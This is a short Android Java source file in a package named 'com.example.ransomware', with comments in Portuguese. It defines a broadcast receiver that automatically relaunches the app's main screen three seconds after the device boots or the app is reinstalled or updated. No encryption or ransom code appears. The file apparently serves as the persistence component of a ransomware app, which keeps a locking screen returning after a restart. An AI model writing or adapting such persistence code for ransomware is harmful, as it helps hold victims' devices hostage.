package com.example.ransomware;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Handler;

public class AutoStartReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        
        // Auto-start após instalação ou boot
        if (Intent.ACTION_BOOT_COMPLETED.equals(action) || 
            Intent.ACTION_MY_PACKAGE_REPLACED.equals(action) ||
            Intent.ACTION_PACKAGE_REPLACED.equals(action)) {
            
            // Aguarda 3 segundos e inicia o app automaticamente
            new Handler().postDelayed(new Runnable() {
                @Override
                public void run() {
                    Intent startIntent = new Intent(context, MainActivity.class);
                    startIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startIntent.addFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP);
                    context.startActivity(startIntent);
                }
            }, 3000);
        }
    }
}